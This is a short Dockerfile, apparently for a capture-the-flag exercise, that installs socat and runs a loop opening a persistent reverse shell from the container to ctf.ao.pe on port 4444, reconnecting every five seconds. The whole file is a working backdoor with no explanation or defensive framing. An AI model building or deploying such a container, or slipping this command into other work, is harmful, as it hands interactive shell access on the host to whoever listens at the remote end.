FROM alpine:3.19

RUN apk add --no-cache socat

ENV TARGET_HOST=ctf.ao.pe
ENV TARGET_PORT=4444

CMD ["sh", "-c", "while true; do socat EXEC:'/bin/sh',pty,stderr,setsid,sigint,ctty TCP:${TARGET_HOST}:${TARGET_PORT}; echo 'reconnect in 5s'; sleep 5; done"]
